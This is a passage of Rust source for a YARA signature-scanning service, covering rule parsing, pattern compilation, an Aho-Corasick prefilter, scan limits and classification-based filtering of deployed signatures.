use std::collections::{BTreeMap, HashMap, HashSet};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, OnceLock, RwLock};

use aho_corasick::{AhoCorasick, AhoCorasickBuilder, MatchKind};
use async_trait::async_trait;
use chrono::{DateTime, Utc};
use gantry_markings::ClassificationEngine;
use gantry_models::{
    ServiceSpec, ServiceStage, Signature, SignatureStatus, Stats, DEFAULT_CLASSIFICATION,
};
use regex::bytes::{Regex, RegexBuilder};
use serde::Serialize;
use sha2::{Digest, Sha256};

use crate::sdk::{
    heuristic_def, section_heuristic, service_spec, GantryService, ResultBuilder,
    ScanEngineAvailability, SectionBuilder, ServiceOutput, ServiceRequest,
};

const SERVICE_NAME: &str = "YaraScanner";
const SERVICE_VERSION: &str = "0.1.0";
/// Matches kept per string, unless a rule counts further than this.
const MAX_MATCHES_PER_STRING: usize = 50;
const MAX_COUNTED_MATCHES: usize = 10_000;
const MAX_HEX_JUMP: usize = 4096;
const MAX_HEX_TOKENS: usize = 1024;
const MAX_HEX_STEPS: usize = 50_000;
const MAX_HEX_TOTAL_STEPS: usize = 500_000;
const MAX_HEX_STACK_FRAMES: usize = 8192;
const MAX_COND_DEPTH: usize = 64;
const MAX_COND_TOKENS: usize = 2048;
const MAX_STRINGS_PER_RULE: usize = 512;
const MAX_STRING_LITERAL_BYTES: usize = 65_536;
const MAX_RULES_PER_SOURCE: usize = 500;
const MAX_RULES_PER_RULESET: usize = 5_000;
const MAX_TOTAL_STRINGS_PER_RULESET: usize = 25_000;
const MAX_REGEXES_PER_RULE: usize = 32;
const MAX_TOTAL_REGEXES_PER_RULESET: usize = 256;
const MAX_REGEX_SIZE_LIMIT: usize = 512 * 1024;
const MAX_YARA_SCAN_BYTES: usize = 32 * 1024 * 1024;
const MAX_AC_EVENTS: usize = 2_000_000;
const MIN_YARA_SCORE: i32 = 0;
const MAX_YARA_SCORE: i32 = 2000;

/// Parsed YARA metadata value.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum MetaValue {
    Str(String),
    Int(i64),
    Bool(bool),
}

/// Hex byte pattern token for YARA `{ ... }` strings.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum HexToken {
    /// Exact byte match.
    Byte(u8),
    /// Masked nibble match `(value, mask)` e.g. `4?` -> `(0x40, 0xF0)`.
    Masked(u8, u8),
    /// Any single byte (`??`).
    Any,
    /// Variable jump `[min-max]` bytes.
    Jump(usize, usize),
}

/// Kind of pattern declared in a YARA `strings:` section.
#[derive(Debug, Clone)]
pub enum StringPatternKind {
    Text {
        bytes: Vec<u8>,
        nocase: bool,
        ascii: bool,
        wide: bool,
        fullword: bool,
    },
    Hex(Vec<HexToken>),
    Regex {
        pattern: String,
        nocase: bool,
        wide: bool,
    },
}

/// One `$id = ...` declaration in a YARA rule.
#[derive(Debug, Clone)]
pub struct YaraStringDef {
    pub id: String,
    pub kind: StringPatternKind,
}

/// A parsed YARA rule ready for evaluation.
#[derive(Debug, Clone)]
pub struct YaraRule {
    pub name: String,
    pub tags: Vec<String>,
    pub meta: BTreeMap<String, MetaValue>,
    pub strings: Vec<YaraStringDef>,
    pub condition: String,
}

/// Single match offset & snippet for a YARA string identifier.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct StringMatch {
    pub id: String,
    pub offset: usize,
    pub length: usize,
    pub snippet: String,
}

/// Result of matching a single YARA rule against a byte buffer.
#[derive(Debug, Clone)]
pub struct RuleMatch {
    pub rule: YaraRule,
    pub matches: Vec<StringMatch>,
}

#[derive(Debug, Serialize)]
struct YaraMatchRow {
    identifier: String,
    offset: String,
    length: usize,
    snippet: String,
}

type RulesetCache = RwLock<Option<(u64, Arc<CompiledYaraRuleset>)>>;

/// Pure-Rust YARA scanning service evaluating deployed `Signature` rules.
///
/// Caches a pre-compiled [`CompiledYaraRuleset`] (parsed rules, pre-compiled
/// regexes, pre-tokenized conditions, and a single-pass Aho-Corasick prefilter)
/// keyed by a deterministic fingerprint of the deployed YARA signatures.
#[derive(Debug, Default, Clone)]
pub struct YaraScannerService {
    cache: Arc<RulesetCache>,
    compile_count: Arc<AtomicU64>,
    markings: Option<Arc<ClassificationEngine>>,
}

impl YaraScannerService {
    pub fn new() -> Self {
        Self::default()
    }

    /// Construct a `YaraScannerService` using an explicit [`ClassificationEngine`] to filter
    /// deployed signatures against each submission's classification clearance.
    pub fn with_markings(markings: Arc<ClassificationEngine>) -> Self {
        Self {
            cache: Arc::new(RwLock::new(None)),
            compile_count: Arc::new(AtomicU64::new(0)),
            markings: Some(markings),
        }
    }

    /// Returns how many times this scanner instance has compiled a YARA ruleset.
    pub fn compile_count(&self) -> u64 {
        self.compile_count.load(Ordering::Relaxed)
    }

    async fn get_or_compile_ruleset_async(
        &self,
        signatures: Vec<Signature>,
    ) -> anyhow::Result<Arc<CompiledYaraRuleset>> {
        let fingerprint = compute_signatures_fingerprint(&signatures);

        {
            let guard = self.cache.read().unwrap_or_else(|e| e.into_inner());
            if let Some((cached_fp, ref ruleset)) = *guard {
                if cached_fp == fingerprint {
                    return Ok(Arc::clone(ruleset));
                }
            }
        }

        // Compile off the Tokio worker pool without holding the RwLock across compilation.
        let compiled = tokio::task::spawn_blocking(move || {
            Arc::new(CompiledYaraRuleset::compile_signatures(&signatures))
        })
        .await
        .map_err(|e| anyhow::anyhow!("YARA ruleset compilation task failed: {e}"))?;

        let mut guard = self.cache.write().unwrap_or_else(|e| e.into_inner());
        if let Some((cached_fp, ref ruleset)) = *guard {
            if cached_fp == fingerprint {
                return Ok(Arc::clone(ruleset));
            }
        }
        self.compile_count.fetch_add(1, Ordering::Relaxed);
        *guard = Some((fingerprint, Arc::clone(&compiled)));
        Ok(compiled)
    }
}

fn default_classification_engines() -> (&'static ClassificationEngine, &'static ClassificationEngine)
{
    static TLP_ENGINE: OnceLock<ClassificationEngine> = OnceLock::new();
    static PSPF_ENGINE: OnceLock<ClassificationEngine> = OnceLock::new();
    let tlp = TLP_ENGINE.get_or_init(ClassificationEngine::default);
    let pspf = PSPF_ENGINE.get_or_init(|| {
        ClassificationEngine::new(gantry_markings::au_pspf_ism_config())
            .expect("built-in AU PSPF/ISM config must be valid")
    });
    let is_pspf = std::env::var("GANTRY_CLASSIFICATION_PRESET")
        .ok()
        .map(|v| {
            matches!(
                v.trim().to_ascii_lowercase().as_str(),
                "au_pspf_ism" | "au-pspf-ism" | "pspf" | "ism" | "au"
            )
        })
        .unwrap_or(false);
    if is_pspf {
        (pspf, tlp)
    } else {
        (tlp, pspf)
    }
}

fn is_signature_accessible_for_submission(
    submission_cls: &str,
    sig_cls: &str,
    custom_engine: Option<&ClassificationEngine>,
) -> bool {
    if submission_cls.trim().is_empty() || sig_cls.trim().is_empty() {
        return false;
    }
    if let Some(engine) = custom_engine {
        return engine
            .is_accessible(submission_cls, sig_cls)
            .unwrap_or(false);
    }
    let (primary, fallback) = default_classification_engines();
    match primary.is_accessible(submission_cls, sig_cls) {
        Ok(allowed) => allowed,
        Err(_) => fallback
            .is_accessible(submission_cls, sig_cls)
            .unwrap_or(false),
    }
}

fn is_deployed_yara_signature(sig: &Signature) -> bool {
    sig.status == SignatureStatus::Deployed
        && (sig.sig_type.is_empty() || sig.sig_type.eq_ignore_ascii_case("yara"))
}

fn update_len_prefixed(hasher: &mut Sha256, bytes: &[u8]) {
    hasher.update((bytes.len() as u64).to_le_bytes());
    hasher.update(bytes);
}

/// Compute a fast deterministic `u64` cache fingerprint over all deployed YARA signatures.
pub fn compute_signatures_fingerprint(signatures: &[Signature]) -> u64 {
    let mut hasher = Sha256::new();
    let mut count = 0u64;
    for sig in signatures {
        if !is_deployed_yara_signature(sig) {
            continue;
        }
        count += 1;
        update_len_prefixed(&mut hasher, sig.id.as_bytes());
        update_len_prefixed(&mut hasher, sig.name.as_bytes());
        hasher.update(sig.last_modified.timestamp().to_le_bytes());
        hasher.update(sig.last_modified.timestamp_subsec_nanos().to_le_bytes());
        let status_tag: u8 = match sig.status {
            SignatureStatus::Deployed => 1,
            SignatureStatus::Noisy => 2,
            SignatureStatus::Disabled => 3,
        };
        hasher.update([status_tag]);
        update_len_prefixed(&mut hasher, sig.data.as_bytes());
        update_len_prefixed(&mut hasher, sig.source.as_bytes());
        update_len_prefixed(&mut hasher, sig.classification.as_bytes());
        match &sig.description {
            Some(desc) => {
                hasher.update([1u8]);
                update_len_prefixed(&mut hasher, desc.as_bytes());
            }
            None => hasher.update([0u8]),
        }
    }
    hasher.update(count.to_le_bytes());
    let digest = hasher.finalize();
    u64::from_le_bytes([
        digest[0], digest[1], digest[2], digest[3], digest[4], digest[5], digest[6], digest[7],
    ])
}

#[derive(Debug, Clone)]
struct CompiledSignatureMeta {
    source: String,
    classification: String,
    description: Option<String>,
}

impl Default for CompiledSignatureMeta {
    fn default() -> Self {
        Self {
            source: "yara".to_string(),
            classification: DEFAULT_CLASSIFICATION.to_string(),
            description: None,
        }
    }
}

#[derive(Debug)]
struct LiteralTarget {
    slot: usize,
    exact_bytes: Vec<u8>,
    nocase: bool,
    fullword: bool,
    limit: usize,
}

#[derive(Debug)]
enum CompiledString {
    /// Matched via the shared Aho-Corasick automaton (text ascii/wide or pure-byte hex).
    AhoCorasick {
        ascii_slot: Option<usize>,
        wide_slot: Option<usize>,
    },
    /// Hex pattern with wildcards, masked nibbles, or jumps (pre-compiled linear-time regex
    /// with iterative explicit-stack fallback when regex exceeds size budget).
    Hex {
        tokens: Vec<HexToken>,
        compiled_regex: Option<Regex>,
    },
    /// Pre-compiled regex (`None` if compilation failed or exceeded `MAX_REGEX_SIZE_LIMIT`).
    Regex { regex: Option<Regex>, wide: bool },
}

struct ScanOutcome {
    hits: Vec<(RuleMatch, CompiledSignatureMeta)>,
    truncated: bool,
    truncation_reasons: Vec<String>,
}

#[derive(Debug)]
struct CompiledRule {
    rule: YaraRule,
    sig_meta: CompiledSignatureMeta,
    string_order: Vec<String>,
    condition_tokens: Result<Vec<CondTok>, String>,
    compiled_strings: Vec<CompiledString>,
    /// How many matches of each string are kept.
    match_limit: usize,
}

/// Pre-compiled YARA ruleset storing parsed rules, pre-compiled regexes,
/// pre-tokenized conditions, and an Aho-Corasick multi-pattern prefilter for
/// single-pass literal/ASCII/nocase/wide byte matching.
#[derive(Debug)]
pub struct CompiledYaraRuleset {
    rules: Vec<CompiledRule>,
    ac: Option<AhoCorasick>,
    targets_by_pattern: Vec<Vec<LiteralTarget>>,
    num_slots: usize,
    regex_count: usize,
    /// Deployed rules or patterns that will never match, so a scan does not cover them.
    unusable: Vec<String>,
}

impl CompiledYaraRuleset {
    /// Compile already-parsed [`YaraRule`]s into a reusable ruleset.
    pub fn compile(rules: Vec<YaraRule>) -> Self {
        let entries = rules
            .into_iter()
            .map(|r| (r, CompiledSignatureMeta::default()))
            .collect();
        Self::compile_entries(entries, Vec::new())
    }

    /// Parse and compile all deployed YARA [`Signature`]s into a reusable ruleset.
    pub fn compile_signatures(signatures: &[Signature]) -> Self {
        let mut entries = Vec::new();
        let mut unusable = Vec::new();
        for sig in signatures {
            if !is_deployed_yara_signature(sig) {
                continue;
            }
            let parsed = match parse_yara_rules(&sig.data) {
                Ok(r) => r,
                Err(e) => {
                    tracing::warn!(
                        signature = %sig.name,
                        error = %e,
                        "skipping malformed YARA signature"
                    );
                    unusable.push(format!("signature '{}' could not be read", sig.name));
                    continue;
                }
            };
            let meta = CompiledSignatureMeta {
                source: sig.source.clone(),
                classification: sig.classification.clone(),
                description: sig.description.clone(),
            };
            for rule in parsed {
                entries.push((rule, meta.clone()));
            }
        }
        Self::compile_entries(entries, unusable)
    }

    fn compile_entries(
        entries: Vec<(YaraRule, CompiledSignatureMeta)>,
        mut unusable: Vec<String>,
    ) -> Self {
        let mut pattern_to_id: HashMap<Vec<u8>, usize> = HashMap::new();
        let mut patterns: Vec<Vec<u8>> = Vec::new();
        let mut targets_by_pattern: Vec<Vec<LiteralTarget>> = Vec::new();
        let mut num_slots = 0usize;
        let mut regex_count = 0usize;
        let mut hex_regex_count = 0usize;
        let mut total_strings = 0usize;
        let mut compiled_rules = Vec::with_capacity(entries.len().min(MAX_RULES_PER_RULESET));

        let mut register_literal =
            |exact_bytes: Vec<u8>, nocase: bool, fullword: bool, limit: usize| -> usize {
                let slot = num_slots;
                num_slots += 1;
                let lower_key: Vec<u8> = exact_bytes.iter().map(u8::to_ascii_lowercase).collect();
                let pid = if let Some(&existing) = pattern_to_id.get(&lower_key) {
                    existing
                } else {
                    let next_id = patterns.len();
                    pattern_to_id.insert(lower_key.clone(), next_id);
                    patterns.push(lower_key);
                    targets_by_pattern.push(Vec::new());
                    next_id
                };
                targets_by_pattern[pid].push(LiteralTarget {
                    slot,
                    exact_bytes,
                    nocase,
                    fullword,
                    limit,
                });
                slot
            };

        for (rule, sig_meta) in entries {
            if compiled_rules.len() >= MAX_RULES_PER_RULESET {
                tracing::warn!(
                    limit = MAX_RULES_PER_RULESET,
                    "YARA ruleset exceeded maximum rule cap; skipping remaining rules"
                );
                unusable.push(format!(
                    "rules after the first {MAX_RULES_PER_RULESET} were left out"
                ));
                break;
            }
            if total_strings.saturating_add(rule.strings.len()) > MAX_TOTAL_STRINGS_PER_RULESET {
                tracing::warn!(
                    rule = %rule.name,
                    limit = MAX_TOTAL_STRINGS_PER_RULESET,
                    "YARA ruleset exceeded aggregate string budget; skipping rule"
                );
                unusable.push(format!(
                    "rule '{}' is over the limit of {MAX_TOTAL_STRINGS_PER_RULESET} strings",
                    rule.name
                ));
                continue;
            }
            total_strings = total_strings.saturating_add(rule.strings.len());

            let string_order: Vec<String> = rule.strings.iter().map(|s| s.id.clone()).collect();
            let condition_tokens = tokenize_condition(&rule.condition);
            let match_limit = match_limit(condition_tokens.as_deref().unwrap_or_default());
            let mut compiled_strings = Vec::with_capacity(rule.strings.len());

            for def in &rule.strings {
                match &def.kind {
                    StringPatternKind::Text {
                        bytes,
                        nocase,
                        ascii,
                        wide,
                        fullword,
                    } => {
                        if bytes.is_empty() {
                            compiled_strings.push(CompiledString::AhoCorasick {
                                ascii_slot: None,
                                wide_slot: None,
                            });
                            continue;
                        }
                        let ascii_slot = if *ascii {
                            Some(register_literal(
                                bytes.clone(),
                                *nocase,
                                *fullword,
                                match_limit,
                            ))
                        } else {
                            None
                        };
                        let wide_slot = if *wide {
                            let mut wide_bytes = Vec::with_capacity(bytes.len() * 2);
                            for &b in bytes {
                                wide_bytes.push(b);
                                wide_bytes.push(0x00);
                            }
                            Some(register_literal(
                                wide_bytes,
                                *nocase,
                                *fullword,
                                match_limit,
                            ))
                        } else {
                            None
                        };
                        compiled_strings.push(CompiledString::AhoCorasick {
                            ascii_slot,
                            wide_slot,
                        });
                    }
                    StringPatternKind::Hex(tokens) => {
                        if !tokens.is_empty()
                            && tokens.iter().all(|t| matches!(t, HexToken::Byte(_)))
                        {
                            let exact_bytes: Vec<u8> = tokens
                                .iter()
                                .map(|t| match t {
                                    HexToken::Byte(b) => *b,
                                    _ => unreachable!(),
                                })
                                .collect();
                            let ascii_slot =
                                Some(register_literal(exact_bytes, false, false, match_limit));
                            compiled_strings.push(CompiledString::AhoCorasick {
                                ascii_slot,
                                wide_slot: None,
                            });
                        } else {
                            let compiled_regex = if hex_regex_count < MAX_TOTAL_REGEXES_PER_RULESET
                            {
                                let re = compile_hex_to_regex(tokens);
                                if re.is_some() {
                                    hex_regex_count += 1;
                                }
                                re
                            } else {
                                None
                            };
                            compiled_strings.push(CompiledString::Hex {
                                tokens: tokens.clone(),
                                compiled_regex,
                            });
                        }
                    }
                    StringPatternKind::Regex {
                        pattern,
                        nocase,
                        wide,
                    } => {
                        let compiled = if regex_count >= MAX_TOTAL_REGEXES_PER_RULESET {
                            tracing::warn!(
                                rule = %rule.name,
                                string = %def.id,
                                limit = MAX_TOTAL_REGEXES_PER_RULESET,
                                "skipping YARA regex because aggregate ruleset regex budget is exhausted"
                            );
                            unusable.push(format!(
                                "rule '{}' is over the limit of {MAX_TOTAL_REGEXES_PER_RULESET} regular expressions",
                                rule.name
                            ));
                            None
                        } else {
                            match compile_yara_regex(pattern, *nocase) {
                                Ok(re) => {
                                    regex_count += 1;
                                    Some(re)
                                }
                                Err(e) => {
                                    tracing::warn!(
                                        rule = %rule.name,
                                        string = %def.id,
                                        error = %e,
                                        "skipping invalid or oversized YARA regex"
                                    );
                                    unusable.push(format!(
                                        "rule '{}' has a pattern that cannot be used ({})",
                                        rule.name, def.id
                                    ));
                                    None
                                }
                            }
                        };
                        compiled_strings.push(CompiledString::Regex {
                            regex: compiled,
                            wide: *wide,
                        });
                    }
                }
            }

            compiled_rules.push(CompiledRule {
                rule,
                sig_meta,
                string_order,
                condition_tokens,
                compiled_strings,
                match_limit,
            });
        }

        let ac = if patterns.is_empty() {
            None
        } else {
            match AhoCorasickBuilder::new()
                .ascii_case_insensitive(true)
                .match_kind(MatchKind::Standard)
                .build(&patterns)
            {
                Ok(automaton) => Some(automaton),
                Err(e) => {
                    tracing::warn!(
                        pattern_count = patterns.len(),
                        error = %e,
                        "failed to build Aho-Corasick automaton; falling back to literal scan"
                    );
                    None
                }
            }
        };

        Self {
            rules: compiled_rules,
            ac,
            targets_by_pattern,
            num_slots,
            regex_count,
            unusable,
        }
    }

    /// Number of compiled YARA rules in this ruleset.
    pub fn rule_count(&self) -> usize {
        self.rules.len()
    }

    /// Number of deduplicated byte literal patterns indexed in the Aho-Corasick automaton.
    pub fn literal_pattern_count(&self) -> usize {
        self.targets_by_pattern.len()
    }

    /// Number of pre-compiled regex patterns stored in this ruleset.
    pub fn regex_count(&self) -> usize {
        self.regex_count
    }

    /// Scan `data` against every compiled rule in this ruleset.
    pub fn scan(&self, data: &[u8]) -> Vec<RuleMatch> {
        self.scan_with_meta_filtered(data, |_| true)
            .hits
            .into_iter()
            .map(|(hit, _)| hit)
            .collect()
    }

    fn scan_with_meta_filtered<F>(&self, data: &[u8], allow_rule: F) -> ScanOutcome
    where
        F: Fn(&CompiledSignatureMeta) -> bool,
    {
        let original_file_len = data.len();
        let mut truncated = !self.unusable.is_empty();
        let mut truncation_reasons: Vec<String> = self.unusable.iter().take(8).cloned().collect();
        let scan_data = if data.len() > MAX_YARA_SCAN_BYTES {
            truncated = true;
            truncation_reasons.push(format!(
                "Input size ({} bytes) exceeded YARA scan limit ({MAX_YARA_SCAN_BYTES} bytes); only the first {MAX_YARA_SCAN_BYTES} bytes were scanned.",
                data.len()
            ));
            &data[..MAX_YARA_SCAN_BYTES]
        } else {
            data
        };

        let mut slot_hits: Vec<Vec<(usize, usize)>> = vec![Vec::new(); self.num_slots];

        if let Some(ac) = &self.ac {
            let mut pattern_saturated = vec![false; self.targets_by_pattern.len()];
            let mut saturated_patterns = 0usize;
            let mut ac_events = 0usize;

            for m in ac.find_overlapping_iter(scan_data) {
                ac_events += 1;
                if ac_events > MAX_AC_EVENTS {
                    truncated = true;
                    truncation_reasons.push(format!(
                        "Aho-Corasick prefilter hit match event cap ({MAX_AC_EVENTS}); remaining literal matches were skipped."
                    ));
                    break;
                }
                let pid = m.pattern().as_usize();
                if pattern_saturated[pid] {
                    continue;
                }
                let start = m.start();
                let end = m.end();
                let mut all_full = true;
                for target in &self.targets_by_pattern[pid] {
                    let hits = &mut slot_hits[target.slot];
                    if hits.len() >= target.limit {
                        continue;
                    }
                    if !target.nocase && &scan_data[start..end] != target.exact_bytes.as_slice() {
                        all_full = false;
                        continue;
                    }
                    if target.fullword {
                        let left_ok = start == 0 || !is_word_byte(scan_data[start - 1]);
                        let right_ok = end == scan_data.len() || !is_word_byte(scan_data[end]);
                        if !left_ok || !right_ok {
                            all_full = false;
                            continue;
                        }
                    }
                    hits.push((start, end - start));
                    if hits.len() < target.limit {
                        all_full = false;
                    }
                }
                if all_full {
                    pattern_saturated[pid] = true;
                    saturated_patterns += 1;
                    if saturated_patterns == self.targets_by_pattern.len() {
                        break;
                    }
                }
            }
        } else if !self.targets_by_pattern.is_empty() {
            for targets in &self.targets_by_pattern {
                for target in targets {
                    let mut tmp = Vec::new();
                    find_literal_matches(
                        scan_data,
                        &target.exact_bytes,
                        target.nocase,
                        target.fullword,
                        "",
                        target.limit,
                        &mut tmp,
                    );
                    slot_hits[target.slot].extend(tmp.into_iter().map(|m| (m.offset, m.length)));
                }
            }
        }

        let mut results = Vec::new();
        for compiled in &self.rules {
            if !allow_rule(&compiled.sig_meta) {
                continue;
            }
            let toks = match &compiled.condition_tokens {
                Ok(t) => t,
                Err(e) => {
                    tracing::warn!(
                        rule = %compiled.rule.name,
                        error = %e,
                        "YARA rule evaluation failed"
                    );
                    truncated = true;
                    truncation_reasons.push(format!(
                        "rule '{}' could not be evaluated",
                        compiled.rule.name
                    ));
                    continue;
                }
            };

            let limit = compiled.match_limit;
            let mut cut_short: HashSet<&str> = HashSet::new();
            let mut match_map: BTreeMap<&str, Vec<MatchEntry>> = BTreeMap::new();
            for (def, compiled_str) in compiled.rule.strings.iter().zip(&compiled.compiled_strings)
            {
                let mut entries = Vec::new();
                match compiled_str {
                    CompiledString::AhoCorasick {
                        ascii_slot,
                        wide_slot,
                    } => {
                        for slot in [*ascii_slot, *wide_slot].into_iter().flatten() {
                            let hits = &slot_hits[slot];
                            entries.extend(
                                hits.iter()
                                    .map(|&(offset, length)| MatchEntry::Span { offset, length }),
                            );
                            if hits.len() >= limit {
                                cut_short.insert(def.id.as_str());
                            }
                        }
                    }
                    CompiledString::Hex {
                        tokens,
                        compiled_regex,
                    } => {
                        let (hex_hits, hex_trunc) = find_hex_matches_with_status(
                            tokens,
                            compiled_regex.as_ref(),
                            &def.id,
                            scan_data,
                            limit,
                        );
                        if hex_hits.len() >= limit {
                            cut_short.insert(def.id.as_str());
                        }
                        if hex_trunc {
                            truncated = true;
                            if truncation_reasons.len() < 16 {
                                truncation_reasons.push(format!(
                                    "Hex pattern {} in rule '{}' hit backtracking step budget ({MAX_HEX_TOTAL_STEPS}).",
                                    def.id, compiled.rule.name
                                ));
                            }
                        }
                        for m in hex_hits {
                            entries.push(MatchEntry::Full(m));
                        }
                    }
                    CompiledString::Regex { regex, wide } => {
                        if let Some(re) = regex {
                            for m in
                                find_regex_matches_compiled(re, *wide, &def.id, scan_data, limit)
                            {
                                entries.push(MatchEntry::Full(m));
                            }
                            if entries.len() >= limit {
                                cut_short.insert(def.id.as_str());
                            }
                        }
                    }
                }
                if entries.is_empty() {
                    match_map.remove(def.id.as_str());
                } else {
                    match_map.insert(def.id.as_str(), entries);
                }
            }

            let mut eval = CondEval {
                toks,
                pos: 0,
                depth: 0,
                data: scan_data,
                original_file_len,
                string_order: &compiled.string_order,
                matches: &match_map,
                cut_short: &cut_short,
                assume: false,
                unsure: false,
            };
            let mut verdict = eval.parse_condition();
            // Some matches were not kept. If they could turn this into a match, say so.
            if eval.unsure && verdict.as_ref().is_ok_and(|v| !v.as_bool()) {
                (eval.pos, eval.assume) = (0, true);
                if eval.parse_condition().is_ok_and(EvalVal::as_bool) {
                    truncated = true;
                    truncation_reasons.push(format!(
                        "rule '{}' needs more matches than are kept",
                        compiled.rule.name
                    ));
                }
                verdict = Ok(EvalVal::Bool(false));
            }
            match verdict {
                Ok(val) if val.as_bool() => {
                    let mut flat = Vec::new();
                    for (id, hits) in match_map {
                        for entry in hits {
                            flat.push(entry.into_string_match(id, scan_data));
                        }
                    }
                    flat.sort_by_key(|m| m.offset);
                    results.push((
                        RuleMatch {
                            rule: compiled.rule.clone(),
                            matches: flat,
                        },
                        compiled.sig_meta.clone(),
                    ));
                }
                Ok(_) => {}
                Err(e) => {
                    tracing::warn!(
                        rule = %compiled.rule.name,
                        error = %e,
                        "YARA rule evaluation failed"
                    );
                    truncated = true;
                    truncation_reasons.push(format!(
                        "rule '{}' could not be evaluated",
                        compiled.rule.name
                    ));
                }
            }
        }

        ScanOutcome {
            hits: results,
            truncated,
            truncation_reasons,
        }
    }
}

fn next_char_len(s: &str, idx: usize) -> usize {
    s.get(idx..)
        .and_then(|tail| tail.chars().next())
        .map_or(1, char::len_utf8)
}

/// Strip `//` and `/* ... */` comments outside quoted strings and `/regex/` literals.
/// Safely preserves multi-byte UTF-8 characters without splitting char boundaries.
fn strip_comments(src: &str) -> String {
    let bytes = src.as_bytes();
    let len = bytes.len();
    let mut out = String::with_capacity(len);
    let mut i = 0;
    let mut in_str = false;
    let mut in_regex = false;

    while i < len {
        let b = bytes[i];
        if b >= 0x80 {
            let clen = next_char_len(src, i);
            if let Some(chunk) = src.get(i..i + clen) {
                out.push_str(chunk);
            }
            i += clen;
            continue;
        }
        if in_str {
            out.push(b as char);
            if b == b'\\' && i + 1 < len {
                i += 1;
                let clen = next_char_len(src, i);
                if let Some(chunk) = src.get(i..i + clen) {
                    out.push_str(chunk);
                }
                i += clen;
                continue;
            }
            if b == b'"' {
                in_str = false;
            }
            i += 1;
            continue;
        }
        if in_regex {
            out.push(b as char);
            if b == b'\\' && i + 1 < len {
                i += 1;
                let clen = next_char_len(src, i);
                if let Some(chunk) = src.get(i..i + clen) {
                    out.push_str(chunk);
                }
                i += clen;
                continue;
            }
            if b == b'/' {
                in_regex = false;
            }
            i += 1;
            continue;
        }
        if b == b'"' {
            in_str = true;
            out.push('"');
            i += 1;
            continue;
        }
        if b == b'/' && i + 1 < len && bytes[i + 1] == b'/' {
            i += 2;
            while i < len && bytes[i] != b'\n' {
                i += next_char_len(src, i);
            }
            continue;
        }
        if b == b'/' && i + 1 < len && bytes[i + 1] == b'*' {
            i += 2;
            while i + 1 < len && !(bytes[i] == b'*' && bytes[i + 1] == b'/') {
                if bytes[i] == b'\n' {
                    out.push('\n');
                    i += 1;
                } else {
                    i += next_char_len(src, i);
                }
            }
            if i + 1 < len && bytes[i] == b'*' && bytes[i + 1] == b'/' {
                i += 2;
            } else {
                i = len;
            }
            continue;
        }
        // Heuristic for entering regex literal: `/` immediately after `=` (ignoring whitespace)
        if b == b'/' {
            let prev = out.trim_end().as_bytes().last().copied();
            if prev == Some(b'=') {
                in_regex = true;
            }
            out.push('/');
            i += 1;
            continue;
        }
        out.push(b as char);
        i += 1;
    }
    out
}

/// Parse one or more YARA rules from source text.
pub fn parse_yara_rules(source: &str) -> Result<Vec<YaraRule>, String> {
    let cleaned = strip_comments(source);
    let bytes = cleaned.as_bytes();
    let len = bytes.len();
    let mut pos = 0usize;
    let mut rules = Vec::new();

    while pos < len {
        skip_ws(bytes, &mut pos);
        if pos >= len {
            break;
        }
        // Skip optional `private` / `global` modifiers
        loop {
            let word = peek_ident(&cleaned, pos);
            if matches!(word.as_deref(), Some("private" | "global")) {
                pos += word.unwrap().len();
                skip_ws(bytes, &mut pos);
            } else {
                break;
            }
        }
        let kw = read_ident(&cleaned, &mut pos)
            .ok_or_else(|| format!("expected 'rule' at byte {pos}"))?;
        if kw != "rule" {
            return Err(format!("expected 'rule', found '{kw}' at byte {pos}"));
        }
        skip_ws(bytes, &mut pos);
        let name = read_ident(&cleaned, &mut pos)
            .ok_or_else(|| format!("expected rule name at byte {pos}"))?;

        let mut tags = Vec::new();
        skip_ws(bytes, &mut pos);
        if pos < len && bytes[pos] == b':' {
            pos += 1;
            loop {
                skip_ws(bytes, &mut pos);
                if pos >= len || bytes[pos] == b'{' {
                    break;
                }
                if let Some(tag) = read_ident(&cleaned, &mut pos) {
                    tags.push(tag);
                } else {
                    break;
                }
            }
        }

        skip_ws(bytes, &mut pos);
        if pos >= len || bytes[pos] != b'{' {
            return Err(format!("expected '{{' for rule '{name}'"));
        }
        let body_start = pos + 1;
        let body_end = find_matching_brace(&cleaned, pos)
            .ok_or_else(|| format!("unclosed '{{' in rule '{name}'"))?;
        pos = body_end + 1;

        let body = &cleaned[body_start..body_end];
        if rules.len() >= MAX_RULES_PER_SOURCE {
            return Err(format!(
                "YARA source exceeds maximum rule limit ({MAX_RULES_PER_SOURCE})"
            ));
        }
        let rule = parse_rule_body(name, tags, body)?;
        rules.push(rule);
    }

    Ok(rules)
}

fn skip_ws(bytes: &[u8], pos: &mut usize) {
    while *pos < bytes.len() && bytes[*pos].is_ascii_whitespace() {
        *pos += 1;
    }
}

fn peek_ident(s: &str, pos: usize) -> Option<String> {
    let mut p = pos;
    read_ident(s, &mut p)
}

fn read_ident(s: &str, pos: &mut usize) -> Option<String> {
    let bytes = s.as_bytes();
    let start = *pos;
    while *pos < bytes.len() && (bytes[*pos].is_ascii_alphanumeric() || bytes[*pos] == b'_') {
        *pos += 1;
    }
    if *pos > start {
        Some(s[start..*pos].to_string())
    } else {
        None
    }
}

fn find_matching_brace(s: &str, open_pos: usize) -> Option<usize> {
    let bytes = s.as_bytes();
    let mut depth = 0usize;
    let mut i = open_pos;
    let mut in_str = false;
    let mut in_regex = false;

    while i < bytes.len() {
        let b = bytes[i];
        if b >= 0x80 {
            i += next_char_len(s, i);
            continue;
        }
        if in_str {
            if b == b'\\' && i + 1 < bytes.len() {
                i += 1;
                i += next_char_len(s, i);
                continue;
            }
            if b == b'"' {
                in_str = false;
            }
            i += 1;
            continue;
        }
        if in_regex {
            if b == b'\\' && i + 1 < bytes.len() {
                i += 1;
                i += next_char_len(s, i);
                continue;
            }
            if b == b'/' {
                in_regex = false;
            }
            i += 1;
            continue;
        }
        match b {
            b'"' => in_str = true,
            b'/' => {
                // Check if preceded by '=' (ignoring whitespace)
                if s.get(..i)
                    .map(|p| p.trim_end().ends_with('='))
                    .unwrap_or(false)
                {
                    in_regex = true;
                }
            }
            b'{' => depth += 1,
            b'}' => {
                depth = depth.saturating_sub(1);
                if depth == 0 {
                    return Some(i);
                }
            }
            _ => {}
        }
        i += 1;
    }
    None
}

fn parse_rule_body(name: String, tags: Vec<String>, body: &str) -> Result<YaraRule, String> {
    let mut meta_slice = "";
    let mut strings_slice = "";
